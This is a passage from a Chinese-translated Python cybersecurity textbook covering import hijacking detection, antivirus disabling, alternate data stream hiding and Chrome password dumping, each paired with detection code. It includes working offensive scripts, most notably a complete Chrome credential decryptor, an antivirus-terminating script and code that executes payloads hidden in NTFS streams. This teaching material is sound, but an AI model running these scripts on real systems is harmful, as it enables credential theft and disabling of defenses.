            for i in imports:
                files = [file for file in f if file.startswith(i+".py")]
                for file in files:
                    filepath = os.path.join(r,file)
                    if i in mods:
                        mods[i].append(filepath)
                    else:
                        mods[i] = [filepath]
                if i in d and \
                    os.path.isfile("".join([r,i,"__init__.py"])):
                    filepath = os.path.join(r,i)
                    if i in mods:
                        mods[i].append(filepath)
                    else:
                        mods[i] = [filepath]
    return mods

imports = getImports()
modules = findModules(imports)
for m in modules:
    if len(modules[m]) > 1:
        print("Duplicate versions of %s found:"%m)
        for x in set(modules[m]):
            print("\t%s" %x)
```

前面的代码示例 `PythonLibraryMismatch.py` 旨在自动化此过程。在识别出另一个模块（称为 test.py）导入的模块后，它会检查是否存在多个可能冲突的模块定义。

##### 识别导入

此过程的第一步是确定 `test.py` 导入的模块，该模块仅包含一个用于 `win32evtlog` 的 `import` 语句。但是，在同一目录中有一个名为 `win32evtlog.py` 的文件，它打印 `Not the real win32evtlog`。由于此文件在 Python 的搜索路径中位置更高，因此它是 `test.py` 导入的内容。

前面我们讨论了简单地导入模块会导致其运行，这包括导入其所有导入。`getImports` 函数利用这一事实来确定 `test.py` 导入了什么。

变量 `sys.modules` 是一个包含所有导入到 Python 中的模块的字典，`sys.modules.keys()` 生成这些模块名称的列表。`getImports` 函数在导入 `test.py` 之前和之后调用此函数，以便查看导入调用带来的变化。

然后使用列表推导式定义变量 `new`，该推导式识别 `after` 中所有未包含在 `before` 中的成员。然而，这包含的数据远多于我们需要的，因为来自同一模块的不同导入（例如 `datetime.datetime` 和 `datetime.timedelta`）将被单独显示。变量 `modules` 使用列表推导式仅获取模块名称，并使用 `set` 进行去重，然后返回。

##### 检测重复项

在上一节中，我们看到可以通过导入 `sys` 并查询 `sys.path` 的值来访问完整的 `PYTHONPATH`。要查找可疑模块，我们希望查看先前导入的模块是否出现在多个位置中。

`findModules` 函数使用 `os.walk` 为目录树中的每个目录生成根路径（`r`）、目录列表（`d`）和文件列表（`f`）。通过遍历 `sys.path` 中的值，我们确保看到 Python 可能正在导入的模块。

检测潜在冲突需要了解 Python 模块的工作方式。模块可以通过两种方式定义：

- 作为 Python 文件（扩展名以 `.py` 开头）
- 作为“包”，即一个以模块命名的目录，其中包含一个 `__init__.py` 文件

如果 `findModules` 找到与第一个描述匹配的文件或与第二个描述匹配的目录，它会将文件位置记录为潜在冲突模块。

最后，`modules` 变量应至少包含一个目录，其中定义了每个包的文件/包。任何具有两个或更多位置的包都将作为潜在可疑项打印出来。

##### 运行代码

在与 `test.py` 和 `win32evtlog.py` 文件相同的目录中运行代码。它应该会产生类似以下的结果（为便于阅读已编辑）：

```
>python PythonLibraryMismatch.py
Not the real win32evtlog
Duplicate versions of test found:
    C:\Users\hepos\AppData\Local\Programs\Python\Python39\Lib\tkinter\test
    C:\Users\hepos\AppData\Local\Programs\Python\Python39\Lib\site-packages\win32comext\adsi\demos\test.py
    C:\Users\hepos\AppData\Local\Programs\Python\Python39\Lib\tkinter\test
    ...
    C:\Users\hepos\Documents\Python for Cybersecurity\Chapter 6\Code\test.py
    ...
Duplicate versions of win32evtlog found:
    C:\Users\hepos\Documents\Freelance\Wiley\Python for Cybersecurity\Chapter 6\Code\win32evtlog.py
    C:\Users\hepos\AppData\Local\Programs\Python\Python39\Lib\site-packages\win32\win32evtlog.pyd
    C:\Users\hepos\AppData\Local\Programs\Python\Python39\Lib\site-packages\win32\win32evtlog.pyd
```

由于 `test.py` 是一个（可以理解的）常见文件名，因此删除了几个条目。它被多次命中这一事实并不可疑。
然而，像 `win32evtlog` 这样的模块被多次命中则更为不寻常。这不是一个常见的名称，如果不是被有意覆盖，其存在应被进一步调查。这可能揭示了恶意模块的存在。

## 总结

在本章中，我们探讨了如何使用 Python 在计算机上实现权限提升。第一组代码示例侧重于在 Windows 注册表中生成和检测登录脚本。
本章的后半部分探讨了 Python 的 `import` 过程如何被攻击者劫持。创建并检测了利用 Python `import` 搜索顺序的恶意模块。

## 建议练习

1.  目前，`LogonScript.py` 只启动一个命令提示符。修改脚本目标，使其执行对攻击者有用的操作。
2.  `DetectLogonScript.py` 确定登录脚本的目标。添加代码以查看该命令当前是否在系统上运行。
3.  修改 `PythonLibraryMismatch.py`，以说明模块的冲突版本是否相同，或突出显示它们的差异。
4.  `PythonLibraryMismatch.py` 目前检测从属模块，例如 `from A import B` 中的 B。更新代码，使得仅当代码以 `from A import B` 形式导入时才包含从属模块。

# 第 6 章
## 规避防御

获取对目标环境的访问权限代表了攻击者在时间和精力上的重大投入。维持这种访问权限需要能够规避防御者的检测和修复。
MITRE ATT&CK 框架的防御规避战术包括 39 种技术，使其成为技术数量最多的战术。图 6.1 显示了防御规避技术的细分。

![](img/975d8ca5deab1803e374b8e58d3ffddc_110_0.png)

## 第 6 章 规避防御

在本章中，我们将重点关注防御规避战术中的两种技术。本章前半部分讨论通过针对防病毒程序来削弱防御，后半部分探讨使用备用数据流（ADS）来隐藏攻击创建的工件。

本章的代码示例存档可在 https://www.wiley.com/go/pythonforcybersecurity 找到，包含以下示例代码文件：

- DetectAntivirusService.py
- TerminateAntivirus.py
- DecoyProcess.py
- AlternateDataStreams.py
- DetectADS.py

### 削弱防御

与网络攻击生命周期的许多阶段一样，防御规避可以主动或被动地执行。削弱防御技术是主动防御规避的一个例子。

这种技术可以通过几种不同的方式来实现，针对不同的防御工具。可以通过禁用日志记录、干扰网络安全工具或以其他方式抑制防御者来削弱防御。

#### 禁用防病毒软件

在本节中，我们将讨论如何使用 Python 通过禁用防病毒软件来削弱防御。防病毒软件的目标是识别、终止并清除系统上检测到的恶意软件。如果恶意软件能在被防病毒软件禁用之前禁用防病毒软件，那么恶意软件可能能够在没有干扰的情况下实现其目标。

在尝试禁用防病毒软件时，同时考虑短期和长期是很重要的。短期内，终止防病毒进程可能会在重启前提供保护；但是，设置为自动运行的防病毒程序将在系统启动时由系统重新启动。完全禁用防病毒软件需要同时禁用这些自动运行功能并终止现有进程。

##### 禁用防病毒软件自动运行

在第 4 章“维持持久性”中，我们讨论了存储在 Windows 注册表中的自动运行键。该章的练习演示了恶意软件如何使用这些自动运行键设置自身自动运行，以及如何检测这些潜在的恶意自动运行键。

然而，这不是程序（合法或恶意）在 Windows 中设置自身自动运行的唯一方式。另一种方式是将自身定义为服务，Windows 服务控制管理器（SCM）将在系统启动或用户登录时自动启动该服务。

这是许多防病毒程序使用的技术，这些服务在 `HKLM\SYSTEM\CurrentControlSet\Services` 中定义。图 6.2 显示了与 Malwarebytes 相关的服务的注册表项。

![](img/975d8ca5deab1803e374b8e58d3ffddc_112_0.png)

与我们之前看到的自动运行键类似，此注册表项包含要运行的可执行文件的位置。它还包含一个名为 **Start** 的值，该值告诉 SCM 应如何处理此服务（见表 6.1）。

**表 6.1：Windows 服务启动代码**

| 值 | 启动类型 | 含义 |
| :--- | :--- | :--- |
| 0x00 | 启动 | 此服务是使用启动卷设备所必需的。 |
| 0x01 | 系统 | 此服务由 I/O 子系统加载。 |
| 0x02 | 自动加载 | 服务始终被加载并运行。 |
| 0x03 | 手动 | 此服务必须由用户手动启动。 |
| 0x04 | 已禁用 | 服务已禁用，不应启动。 |

表 6.1 显示了这些代码的含义。在这种情况下，我们正在寻找代码 0x02。这是将在系统启动/用户登录时自动加载但不属于底层系统的服务的代码。

```
**DetectAntivirusService.py**

python
import winreg

av_list = ["MBAM"]
reghive = winreg.HKEY_LOCAL_MACHINE
regpath = "SYSTEM\CurrentControlSet\Services"
try:
    key = winreg.OpenKey(reghive, regpath, 0, access=winreg.KEY_READ)
    numKeys = winreg.QueryInfoKey(key)[0]
    for i in range(numKeys):
        subkey = winreg.EnumKey(key, i)
        for name in av_list:
            if name in subkey:
                subPath = "%s\%s" % (regpath, subkey)
                k = winreg.OpenKey(reghive, subPath, 0, winreg.KEY_READ)
                numVals = winreg.QueryInfoKey(k)[1]
                for j in range(numVals):
                    val = winreg.EnumValue(k, j)
                    if val[0] == "Start" and val[1] == 2:
                        print("Service %s set to run automatically" % subkey)
except Exception as e:
    print(e)
```

代码示例 `DetectAntivirusService.py` 使用此信息来识别由 SCM 自动运行的防病毒服务。在这种情况下，它专门查找名为 MBAM（代表 Malwarebytes Anti-Malware）的服务，但 `av_list` 字段可以扩展以包含其他防病毒软件的关键词。

`DetectAntivirusService` 使用 `winreg` 库中的 `QueryInfoKey` 和 `EnumKey` 来搜索 `HKLM\SYSTEM\CurrentControlSet\Services` 下的键列表。如果某个服务与 `av_list` 变量中的关键词匹配，它将使用 `QueryInfoKey` 和 `EnumValue` 来查找此键下的 `Start` 值。如果此值等于 0x02，则代码打印服务的名称。

使用命令 `python DetectAntivirusService.py` 运行代码，如果系统上安装了 Malwarebytes，应产生类似以下的结果：

```
>python DetectAntivirusService.py
Service MBAMChameleon set to run automatically
Service MBAMService set to run automatically
```

如图所示，找到了两个可能与 Malwarebytes 相关并自动运行的服务。

按照目前的编写方式，前面的代码示例对检测到的防病毒服务没有采取任何操作，但可以轻松修改以执行操作。如表 6.1 所示，`Start` 值为 0x04 会禁用该服务。以写权限（需要管理员权限）打开相应的键并调用 `SetValueEx` 可以禁用防病毒软件的运行。

##### 终止进程

禁用防病毒进程的自动运行功能仅能确保其不会在系统启动或用户登录时自动运行，并不会终止当前正在运行的防病毒实例。对于当前在系统上运行的恶意软件而言，这些活跃的防病毒进程才是更值得关注的问题。

```python
TerminateAntivirus.py

import psutil, os, signal

av_list = ["notepad"]

# 查找并终止进程
for process in psutil.process_iter():
    for name in av_list:
        if name in process.name():
            os.kill(process.pid, signal.SIGTERM)
```

代码示例 `TerminateAntivirus.py` 使用 Python 的 `psutil` 模块和信号来识别并终止与防病毒程序相关的进程。Python 的 `psutil` 库中包含 `process_iter` 函数，该函数允许遍历系统当前运行的进程列表。程序会遍历此列表，并检查是否有任何进程名称与防病毒关键词列表中的名称匹配。

如果匹配，则可以使用 `signal` 库来终止进程。在 Windows 和 Linux 中，信号允许不同进程之间进行异步通信。有几种不同的信号可以指示程序终止，包括以下几种：

- **SIGINT**：由键盘中断（如 Ctrl+C）发送。
- **SIGKILL**：强制终止目标进程。
- **SIGTERM**：请求终止目标进程，可以被捕获或忽略。允许更优雅地关闭。

不同的操作系统对信号的支持程度各不相同。在此例中，代码使用 `SIGTERM` 来请求终止目标进程。

请注意，此代码使用 `notepad` 作为目标进程的关键词。运行一个记事本或 Notepad++ 实例，然后运行该程序。这应该会导致记事本或 Notepad++ 进程被终止。

对实际的防病毒程序运行此代码可能并不总是产生预期的结果。例如，Malwarebytes 的高级版包含自我保护功能，会阻止其以这种方式被终止。

##### 创建诱饵防病毒进程

上一节讨论了应用程序如何搜索并破坏与防病毒相关的进程。这包括在 Windows 注册表中识别并禁用防病毒进程的自动运行键，以及查找并终止正在运行的防病毒进程。

作为防御者，检测和逆转对自动运行键的修改仅需对 `DetectAntivirusService` 进行轻微修改。目前，该代码搜索 `Start` 值为 0x02 的与防病毒相关的服务，并可以修改为将这些值设置为 0x04 以禁用这些服务。将这些值翻转为搜索 `Start` 值为 0x04 并将其设置为 0x02，则可以重新启用任何以这种方式禁用了自动运行功能的防病毒进程。

```python
DecoyProcess.py

import signal, sys
from setproctitle import setproctitle
from time import sleep

def terminated(signum, frame):
    pass

decoy_name = "notepad"
setproctitle(decoy_name)
signal.signal(signal.SIGTERM, terminated)
signal.signal(signal.SIGINT, terminated)
siginfo = signal.sigwaitinfo({signal.SIGINT, signal.SIGTERM})
with open("terminated.txt", "w+") as f:
    f.write("Process terminated by %d\n" % siginfo.si_pid)
sys.exit(0)
```

代码示例 `DecoyProcess.py` 旨在应对上一节中展示的另一种威胁。`DecoyProcess` 设计为在伪装成防病毒进程时运行。它通过使用 `setproctitle` 来更改其进程名称来实现这一点。如果有任何东西试图终止该进程，代码会尝试在干净退出之前报告此尝试。

不同的操作系统对信号的实现方式不同，Windows 中 `SIGINT`、`SIGKILL` 和 `SIGTERM` 的实现与 Linux 标准不匹配。这些信号要么仅在进程内相关，要么转换为 `SIGKILL`，后者会在进程有机会捕获信号或运行代码之前终止执行。

因此，`DecoyProcess` 只能在 Linux 上有效运行。

##### 捕获信号

如前所述，信号旨在允许进程之间进行异步通信。虽然存在多种具有不同用途的信号，但此处相关的三个信号是 SIGINT、SIGKILL 和 SIGTERM。

DecoyProcess 使用 Python 的 `signal` 库通过 `signal.signal` 为某些信号定义自己的处理程序。此函数接受要监听的信号以及当该信号被捕获时要执行的函数作为输入。在此例中，此函数是 `terminated`，它不执行任何操作。

请注意，代码示例仅为 SIGINT 和 SIGTERM 定义了信号处理程序，而没有为 SIGKILL 定义。原因是这两个终止信号允许进程运行一些代码并优雅地退出。尝试捕获 SIGKILL 是毫无意义的，因为进程将在运行任何清理代码之前被强制终止。

定义信号处理程序后，DecoyProcess 调用 `sigwaitinfo`，这会使执行停止，直到接收到 SIGINT 或 SIGTERM 信号。当这种情况发生时，进程会将终止进程的 PID 打印到 `terminated.txt` 并干净地退出。

##### 运行代码

在一个终端窗口中，运行 `python DecoyProcess.py`。在同一系统的另一个终端窗口中，运行 `python TerminateAntivirus.py`。

一旦 TerminateAntivirus 开始运行，DecoyProcess 就会停止。在其运行的目录中，应该会出现一个名为 `terminated.txt` 的文件，输出类似于以下内容：

```
$ cat terminated.txt
Process terminated by 1823
```

在此例中，1823 是 TerminateAntivirus 进程的 PID。监控此文件的脚本不仅可以检测到进程被终止（并重新启动它），还可以识别并响应终止它的恶意软件。

### 隐藏痕迹

如果“破坏防御”是主动防御规避技术的一个例子，那么“隐藏痕迹”则是一种被动技术。此技术不是直接针对目标系统上的网络安全解决方案，而是试图隐藏在攻击过程中创建的文件、进程和其他痕迹。

攻击可以创建各种不同的痕迹，例如文件、用户帐户等。在本节中，我们将重点讨论如何隐藏文件及其包含的数据，以避免被防御者检测到。

#### 在备用数据流中隐藏文件

数据可以通过多种方式隐藏在 Windows 文件系统中，其有效性各不相同。例如，Windows 提供了隐藏文件属性，除非设置为“显示隐藏的文件和文件夹”，否则会阻止文件在 Windows 资源管理器中显示。

备用数据流是在 Windows 引入其新技术文件系统（NTFS）时创建的一种更有效的隐藏数据的方法。ADS 的目标是提供与 Mac 的分层文件系统（HFS）及其资源分支的兼容性。

当文件被压缩和解压缩时，备用数据流不会被保留。运行以下命令以创建本示例中使用的包含 ADS 的文件：

```
echo This is a benign file > benign.txt
echo net accounts > benign.txt:commands.txt
type c:\windows\system32\notepad.exe > benign.txt:malicious.exe
echo Results: > benign.txt:results.txt
```

##### 探索备用数据流

在 NTFS 中，文件由一组属性组成。默认情况下，文件包含一个未命名的属性，其中包含文件的文本。因为这些属性是根据其用途标记的，所以在某些工具中也可能显示为 `$DATA`。

在包含 `benign.txt` 的目录中打开命令提示符。使用 `dir benign.txt` 对该文件执行目录列表，应产生包含以下内容的输出：

```
>dir benign.txt
...
08/12/2021  12:40 PM                24 benign.txt
               1 File(s)             24 bytes
...
```

请注意，该文件显示为包含 24 字节的数据。

现在，运行命令 `type benign.txt` 以打印文件内容，产生以下输出：

```
>type benign.txt
This is a benign file
```

该文件包含24个字符，对应`dir`命令显示的24字节。默认情况下，`dir`仅查看主数据流，其字节数基于此计算。

使用`/R`标志，`dir`命令可以显示备用数据流。输入`dir /R benign.txt`应产生以下结果：

```
>dir /R benign.txt
...
08/12/2021  12:40 PM                24 benign.txt
                                    12 benign.txt:commands.txt:$DATA
                               211,968 benign.exe:malicious.exe:$DATA
                                    11 benign.exe:results.txt:$DATA
                1 File(s)             24 bytes
...
```

现在，我们看到`benign.txt`文件中存在三个额外的流。`malicious.exe`流比原始文件大得多，但`dir`仍然报告单个文件包含24字节。

`type`命令无法打印备用数据流的内容，但记事本可以打开它们。输入命令`notepad benign.txt:commands.txt`会打开一个记事本窗口，其中包含命令`net accounts`。此终端命令打印出系统中存在的用户账户信息。

##### Python中的备用数据流

我们已经看到`benign.txt`文件隐藏了几个不同的数据流。这里的Python代码示例`AlternateDataStreams.py`旨在利用这些数据流：

```
AlternateDataStreams.py

import os

def buildADSFilname(filename, streamname):
    return filename+":"+streamname

decoy = "benign.txt"
resultfile = buildADSFilname(decoy, "results.txt")
commandfile = buildADSFilname(decoy, "commands.txt")

# Run commands from file
with open(commandfile, "r") as c:
    for line in c:
        os.system(line.strip() + " >> " + resultfile)

# Run executable
exefile = "malicious.exe"
exepath = os.path.join(os.getcwd(), buildADSFilname(decoy, exefile))
os.system("wmic process call create "+exepath)
```

正如我们在本章前面使用`dir`和`notepad`所看到的，通过将基础文件名与流名组合并使用冒号作为分隔符，可以访问备用数据流。前面代码中显示的`buildADSFilename`函数对传递给它的任何文件和流名执行此操作。

在调查`commands.txt`流时，我们看到它包含`net accounts`终端命令。此Python文件打开此流，并使用`os.system`运行其中包含的命令，将结果打印到`results.txt`流。

`benign.txt`文件还包含一个名为`malicious.exe`的可执行文件流。使用`os.system`函数和Windows管理工具命令行实用程序，Python可以创建一个运行此可执行文件代码的进程。

##### 运行代码

此Python文件不执行任何特权操作，也不需要特殊权限。使用`python AlternateDataStreams.py`运行它将在终端中产生一些输出，报告调用`wmic process call create`的结果。

运行代码后，任务栏中应可见一个`notepad`实例。这是使用WMIC启动的“恶意”可执行文件，但此程序也可用于传递恶意软件。通过将数据隐藏在备用数据流中并从单独的Python文件运行它，恶意软件变得更难检测。

现在，运行命令`dir /R benign.txt`。这应产生类似于以下结果：

```
>dir /R benign.txt
...
08/15/2021  09:52 AM                24 benign.txt
                                 15 benign.txt:commands.txt:$DATA
                            211,968 benign.txt:malicious.exe:$DATA
                                587 benign.txt:results.txt:$DATA
               1 File(s)             24 bytes
...
```

请注意，`results.txt`流现在具有更大的文件大小。使用`notepad benign.txt:results.txt`打开它应显示`net accounts`命令返回的结果。

#### 检测备用数据流

备用数据流可用于合法目的。例如，从互联网下载的PDF通常具有`Zone.Identifier`流，用于标识PDF的来源。

然而，备用数据流也可能是恶意的。此外，如上一节中对`dir`和`type`的调用所示，备用数据流在Windows命令行实用程序中的支持不一致，使其更难以检测和监控。

```
DetectADS.py

import os,re,subprocess

def findADS(d):
    for dirpath,dirnames,filenames in os.walk(d):
        for file in filenames:
            filename = os.path.join(dirpath,file)
            cmd = "Get-Item -path "+ filename + " -stream * "
            cmd += "| Format-Table -Property "Stream" \n                    -HideTableHeaders"
            results = subprocess.run([
                "powershell",
                "-Command",
                cmd],capture_output=True)
            streams = results.stdout.decode("utf-8").split("\r\n")
            streams = [s.strip() for s in streams]
            streams = [s for s in streams if len(s) > 1]
            if len(streams)> 1:
                print("ADS detected for %s" % filename)
                for s in streams[1:]:
                    print("\t%s" % s)

findADS(".")
```

代码示例`DetectADS.py`旨在搜索指定目录中是否存在备用数据流。为此，它使用Windows PowerShell列出文件的流，然后从输出中解析流名。

##### 使用Python遍历目录

在目录中有效搜索备用数据流需要能够执行递归目录遍历。如果代码仅查看顶级目录中的文件，则很容易遗漏某些内容，或者需要为每个子目录独立运行。

我们不必手动编写递归搜索，而是可以使用`os.walk`。给定一个根目录，`walk`函数为树中的每个子目录生成一个包含三个结果的元组：

- **dirpath**：当前正在搜索的目录
- **dirnames**：此目录中的子目录列表
- **filenames**：此目录中的文件列表

通过迭代`os.walk`每个结果元组中的文件列表，我们可以检查每个文件是否存在备用数据流。要获取完整的文件名，我们需要使用`os.path.join`将其与`dirpath`的值组合，该函数为操作系统插入适当的分隔符（Windows中为`\`）。

##### 使用PowerShell检测备用数据流

顾名思义，Windows PowerShell是Windows终端或shell的更强大版本。它可以在Windows开始菜单中的Windows PowerShell下找到。

`DetectADS`使用PowerShell中的`Get-Item`实用程序，并提供以下参数：

- `-path`：指定要检查的文件。
- `-stream`：传递`*`表示列出所有流。

在PowerShell中为`benign.txt`运行此命令应产生类似于以下结果：

```
> Get-Item -path benign.txt -stream *

PSPath            : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads\benign.txt::$DATA
PSParentPath      : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads
PSChildName       : benign.txt::$DATA
PSDrive           : C
PSProvider        : Microsoft.PowerShell.Core\FileSystem
PSIsContainer     : False
FileName          : C:\Users\hepos\Downloads\benign.txt
Stream            : :$DATA
Length            : 21

PSPath            : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads\benign.txt:commands.txt
PSParentPath      : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads
PSChildName       : benign.txt:commands.txt
PSDrive           : C
PSProvider        : Microsoft.PowerShell.Core\FileSystem
PSIsContainer     : False
FileName          : C:\Users\hepos\Downloads\benign.txt
Stream            : commands.txt
Length            : 12

PSPath            : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads\benign.txt:malicious.exe
PSParentPath      : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads
PSChildName       : benign.txt:malicious.exe
PSDrive           : C
PSProvider        : Microsoft.PowerShell.Core\FileSystem
PSIsContainer     : False
FileName          : C:\Users\hepos\Downloads\benign.txt
Stream            : malicious.exe
Length            : 881552

PSPath            : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads\benign.txt:results.txt
PSParentPath      : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads
PSChildName       : benign.txt:results.txt
PSDrive           : C
PSProvider        : Microsoft.PowerShell.Core\FileSystem
PSIsContainer     : False
FileName          : C:\Users\hepos\Downloads\benign.txt
Stream            : results.txt
Length            : 576
```

请注意，此输出包含的数据比我们需要的多得多。我们想要的结果名为`Stream`，它提供文件中每个流的名称。

##### 解析PowerShell输出

PowerShell还提供了一个名为`Format-Table`的命令，允许我们定义输出的格式。代码使用命令`Format-Table -Property "Stream" -HideTableHeaders`仅打印文件中每个流的`Stream`属性。

通过键入`Get-Item -path benign.txt -stream * | Format-Table -Property "Stream" -HideTableHeaders`在PowerShell中运行完整命令。这应产生以下结果：

```
> Get-Item -path benign.txt -stream * | Format-Table -Property "Stream" -HideTableHeaders

:$DATA
commands.txt
malicious.exe
results.txt
```

可以使用以下代码在Python中轻松解析此数据：

```
streams = results.stdout.decode("utf-8").split("\r\n")
streams = [s.strip() for s in streams]
streams = [s for s in streams if len(s) > 1]
```

此代码将命令的输出解码为字符串，并按 `\r\n` 分割成行。第一个列表推导式去除空白字符，第二个则删除空字符串。

每个文件都有一个名为 `$Data` 的默认流，其中包含文件的文本内容。如果流的数量大于一（即除了这个默认流之外还包含其他流），程序将打印其他备用数据流的名称。

##### 运行代码

我们知道 `benign.txt` 文件包含 ADS，但这段 Python 代码执行的是更通用的搜索。在包含 `benign.txt` 的目录树中运行它，应该会产生类似以下的结果：

```
>python DetectADS.py
...
ADS detected for .\benign.txt
    commands.txt
    malicious.exe
    results.txt
...
```

在这里，我们看到代码正确识别了附加到 `benign.txt` 的 ADS，这些 ADS 的存在和名称值得进一步调查。根据运行代码的目录树内容，您可能会看到其他具有备用数据流的文件，例如下载的 PDF 的 `Zone.Identifier`。

## 总结

本章探讨了攻击者在目标系统上规避防御的各种方式。这包括主动技术（如破坏防病毒程序）和被动技术（如隐藏痕迹）。

本章前半部分展示了如何使用 Python 禁用防病毒程序，以及如何使用它来检测这些技术。后半部分的演示利用了备用数据流来隐藏数据和可执行文件，并展示了如何使用 Python 搜索 ADS 的存在。

## 建议练习

1.  修改 `DetectAntivirusService.py`，通过将其 `Start` 值设置为 `0x04` 来禁用检测到的服务。
2.  重写 `DetectAntivirusService.py`，使其为防御者服务。
3.  在此重写的文件中添加代码，以查看防病毒软件是否正在运行，如果未运行则启动它。
4.  编写一个 Python 脚本，监控 `terminated.txt` 文件，查看诱饵进程是否已被终止，如果已终止则重新启动它。

# 第 7 章
访问凭证

用户凭证对攻击者来说可能非常宝贵。拥有凭证，攻击者可以扩展和深化对目标系统的访问，实现持久化，并使其活动更难被防御者检测到。
MITRE ATT&CK 框架包含 15 种凭证访问技术，如图 7.1 所示。

![](img/975d8ca5deab1803e374b8e58d3ffddc_126_0.png)

# 第 7 章 ■ 访问凭证

在本章中，我们将探讨两种截然不同的捕获用户凭证的方法。本章的第一部分将探索如何从 Web 浏览器中转储在线账户的登录凭证，这是“来自密码存储的凭证”技术下的一个子技术。本章的其余部分讨论了使用 Python 的 scapy 库从未加密的网络流量中嗅探凭证（在 MITRE ATT&CK 中称为网络嗅探）。

本章的代码示例档案可在 https://www.wiley.com/go/pythonforc ybersecurity 找到，包含以下示例代码文件：

-   ChromeDump.py
-   DetectLocalStateAccess.py
-   NetworkCredentialSniffing.py
-   DecoyCredentials.py

### 来自密码存储的凭证

用户凭证缓存在各种位置和几种不同的格式中。许多应用程序会存储密码哈希用于身份验证，这些哈希值可能被破解以获取相关密码。然而，应用程序也可能以原始形式存储密码。例如，密码管理器这样做是为了允许它们代表用户登录。如果攻击者能够访问密码管理器缓存的凭证，他们就可以立即访问用户的账户，而无需经历密码破解的麻烦和不确定性。

#### 从 Web 浏览器转储凭证

大多数现代 Web 浏览器都内置了密码缓存功能。每当它们检测到登录新站点时，它们会提供保存用户名和密码的选项，以便将来自动登录。虽然这很方便，但也可能带来安全问题。为了提供无缝体验，这些密码通常使用用户的 Windows 密码和底层操作系统的内置加密技术进行保护。这意味着任何有权访问用户账户的应用程序也可以访问这些密码。

```python
ChromeDump.py
import os
import json
from base64 import b64decode
import sqlite3
from win32crypt import CryptUnprotectData
from Cryptodome.Cipher import AES
import shutil

def getMasterKey(localState):
    with open(localState, "r") as f:
        state = json.loads(f.read())
    masterKey = b64decode(state["os_crypt"]["encrypted_key"])[5:]
    masterKey = CryptUnprotectData(masterKey, None, None, None, 0)[1]
    return masterKey

def decryptPassword(buff, masterKey):
    IV = buff[3:15]
    ciphertext = buff[15:]
    aes = AES.new(masterKey, AES.MODE_GCM, IV)
    plaintext = aes.decrypt(ciphertext)
    password = plaintext[:-16].decode()
    return password

path = os.path.join(os.environ['USERPROFILE'],
    r'AppData\Local\Google\Chrome\User Data')
localState = os.path.join(path, "Local State")
loginData = os.path.join(path, "default", "Login Data")
masterKey = getMasterKey(localState)
shutil.copy2(loginData, "Login Data")
conn = sqlite3.connect("Login Data")
cursor = conn.cursor()
try:
    c = "SELECT action_url, username_value, password_value FROM logins"
    cursor.execute(c)
    for r in cursor.fetchall():
        url = r[0]
        username = r[1]
        ciphertext = r[2]
        try:
            decryptedPassword = decryptPassword(ciphertext, masterKey)
            if len(username) > 0:
                print("%s" % url)
                print("\tUsername: %s" % username)
                print("\tPassword: %s" % decryptedPassword)
        except:
            continue
except Exception as e:
    pass
cursor.close()
conn.close()
try:
    os.remove("Login Data")
except Exception as e:
    pass
```

Google Chrome 就是这些 Web 浏览器之一。代码示例 `ChromeDump.py` 访问 Chrome 缓存的数据并解密嵌入的密码。

##### 访问 Chrome 主密钥

Google Chrome 使用两级加密来保护用户密码数据。实际密码使用高级加密标准（AES）加密，主密钥则由 Windows 操作系统保护。
加密密钥存储在 `C:\Users\<username>\AppData\Local\Google\Chrome\User Data\Local State`。此文件包含以 JSON 格式存储的 Base64 编码数据。在文件中搜索字符串 `os_crypt` 将产生类似以下的内容：

```
"os_crypt": {"encrypted_key": "RFBBUEkBAAAA0Iyd3wEV0RGMegDAT8KX6wEAAAALQSdu/Ej6RK7YXNuB2Fp1AAAAAAABmAAAAAQAAIAAAJGQbFTfMvSUcBXz3PLtm8HlFeSEt2rRI64CDWf4ThIAAAAAAA6AAAAAAgAAADPBx4NIvAW3hdkKRF+JD8QphvwxIy133A0hIT0ZZVr0MAAAADC9er80t1HcTs5ZamQEJIsqdDUNUx+K71TmHW+rV91DMduEyEi0+CuMNFpYNVZ0EAAAABMPnYPGtM0J40nc1una4/gbSMgZDkVc3pFBBMdCgh8pJTLguijOHNG1GFWeuZ0YC/u5/Ez6GzCUoQi1QWeMM"}
```

在这里，我们看到 JSON 文件中有一个 Base64 编码的数据块。以下代码片段从中提取主密钥：

```python
def getMasterKey(localState):
    with open(localState, "r") as f:
        state = json.loads(f.read())
    masterKey = base64.b64decode(state["os_crypt"]["encrypted_key"])[5:]
    masterKey = CryptUnprotectData(masterKey, None, None, None, 0)[1]
    return masterKey
```

使用 `json` 和 `base64` Python 模块，代码获取此 Base64 编码的数据块并对其进行解码。这会产生一个使用 Windows 内置加密模块创建的密文。
我们可以通过调用 Windows 数据保护 API（DPAPI）公开的 `CryptUnprotectData` 来解密此数据并提取原始主密钥。由于用户账户已登录，操作系统可以访问用户密码，这是解密数据所需的。`getMasterKey` 函数返回用于加密密码数据的密钥。

##### 查询 Chrome 登录数据数据库

掌握了主密钥，就可以解密 Chrome 登录数据库中包含的密码。默认用户数据库存储在 `C:\Users\<username>\AppData\Local\Google\Chrome\User Data\default\Login Data`。

如果Chrome正在运行，此文件将无法访问，因此代码使用`shutil.copy2`创建了它的本地副本。随后可以使用`sqlite3` Python库对其进行查询。在Chrome密码数据库中，我们需要名为`logins`的表。其中，`action_url`、`username_value`和`password_value`列分别包含各种在线账户的URL、用户名和密码。SQL查询`SELECT action_url, username_value, password_value FROM logins`将获取这些结果，而调用`cursor.fetchall`将获取该调用返回的记录。在这些结果中，URL和用户名不被视为敏感信息，因此它们以未加密形式存储。另一方面，密码则使用从`Local State`文件中提取的主密钥通过AES加密。

##### 解析输出与解密密码

AES加密算法是一种分组密码，这意味着它以固定大小的块加密数据。因此，在使用AES设置加密时，需要几项数据：

- **密钥：** 用于加密/解密的密钥。在本例中，这是之前提取的主密钥。
- **操作模式：** 定义正在加密/解密的不同块之间的关系。Chrome使用伽罗瓦计数器模式（GCM）。
- **初始化向量（IV）：** 某些操作模式需要一个唯一的随机输入用于第一次加密操作。这是一个公开值，与加密密码一起存储。

